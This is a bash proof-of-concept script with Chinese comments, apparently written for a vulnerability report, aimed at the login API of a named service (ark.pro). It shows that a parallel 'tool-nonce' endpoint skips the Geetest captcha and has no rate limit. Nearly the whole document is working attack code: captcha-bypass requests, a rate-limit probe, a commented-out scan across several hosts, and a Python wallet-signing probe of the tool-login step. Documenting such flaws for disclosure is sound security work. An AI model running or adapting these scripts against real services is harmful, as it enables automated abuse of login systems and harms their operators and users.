#!/usr/bin/env bash
# 并行 tool-* 登录链免 Geetest 签发 nonce —— 定性脚本（可直接复用）
# 用法: bash tool_nonce_nocaptcha.sh https://<API_HOST> 0x<40hex EVM 地址>
# 前置: 尽量 --noproxy '*' 直连源站；无需账号/验证码/伪造头
set -u
T=${1:?base url, e.g. https://api.example.com}
ADDR=${2:-0xe70b495E04e676d0236023646d1A63A22Fe8C600}
C="curl -sk --noproxy '*' --http1.1 -m 15"
hr(){ printf '\n=== %s ===\n' "$*"; }

hr "Step 0 基线：标准登录链 /v1/auth/nonce（预期 403 Geetest token is required）"
$C -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/nonce" \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 1 并行工具链 /v1/auth/tool-nonce（判据：200 且 body 含 nonce）"
$C -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/tool-nonce" \
  -H 'Content-Type: application/json' -H 'Origin: https://www.ark.pro' \
  -d "{\"address\":\"$ADDR\"}"

hr "Step 2 无限流探测（连发 5 次任意地址，判据：全 200、无 429）"
for i in 1 2 3 4 5; do
  printf 'attempt%d: ' "$i"
  $C -o /dev/null -w '%{http_code}\n' -X POST "$T/v1/auth/tool-nonce" \
    -H 'Content-Type: application/json' \
    -d "{\"address\":\"0x$(printf '%040d' "$i")\"}"
done

hr "Step 3 边界复核：tool-login 提交垃圾签名（预期 400 error.invalidSignature）"
SIG="0x$(printf '11%.0s' $(seq 1 65))"
$C -w '\n[HTTP %{http_code}]\n' -X POST "$T/v1/auth/tool-login" \
  -H 'Content-Type: application/json' \
  -d "{\"address\":\"$ADDR\",\"signature\":\"$SIG\"}"

# ---- 多主机扫（部署漂移判定）----
# for h in api apiv2 0xfantasy galaxy-reunion; do
#   printf '%-16s ' "$h"
#   $C -o /dev/null -w '%{http_code}\n' -X POST "https://$h.ark.pro/v1/auth/tool-nonce" \
#     -H 'Content-Type: application/json' -d "{\"address\":\"$ADDR\"}"
# done

# ---- 自建钱包走 tool-login，做「到哪一步为止」的判定 ----
cat <<'PY' > /tmp/tool_login_probe.py
# 用法: python3 tool_login_probe.py https://<API_HOST>
import sys, requests
from eth_account import Account
from eth_account.messages import encode_defunct

base = sys.argv[1].rstrip('/')
acct = Account.from_key("0x" + "11" * 32)          # 换成自己的私钥；仅测试用
s = requests.Session(); s.trust_env = False         # 不走系统代理

nonce = s.post(f"{base}/v1/auth/tool-nonce",
               json={"address": acct.address}, timeout=15).json()["nonce"]
print("nonce:", nonce)

# 关键：签名对象是 nonce 原文，含 "message for login: " 前缀
sig = acct.sign_message(encode_defunct(text=nonce)).signature.hex()
if not sig.startswith("0x"):
    sig = "0x" + sig

r = s.post(f"{base}/v1/auth/tool-login",
           json={"address": acct.address, "signature": sig}, timeout=15)
print(r.status_code, r.text[:300])
# 400 error.invalidSignature -> 签名与 address 不匹配 / 签名对象写错
# 404 error.userNotFound     -> 地址未注册（本漏洞价值到此为止）
# 200 + token                -> 进入账号接管范畴，必须回读私有数据对账
PY

# 判读
#  403 Geetest (标准链) + 200 nonce (tool-nonce) -> 验证码门禁在并行链路上缺失，成立
#  两边都 403 -> 已修复，或命中了边缘层（body 是 HTML 挑战页则属后者）
#  429 -> 有限流；"验证码缺失"仍成立，但"无速率限制"这半条不成立
#
# 边界（必须在报告里写清）：tool-login 会把签名与 address 做 ecrecover 强绑定，
# 且要求地址已注册，因此本漏洞 = 「反自动化控制失效 + 无限制签发 nonce」，
# 不等于账号接管。拿到会话后才谈接管。
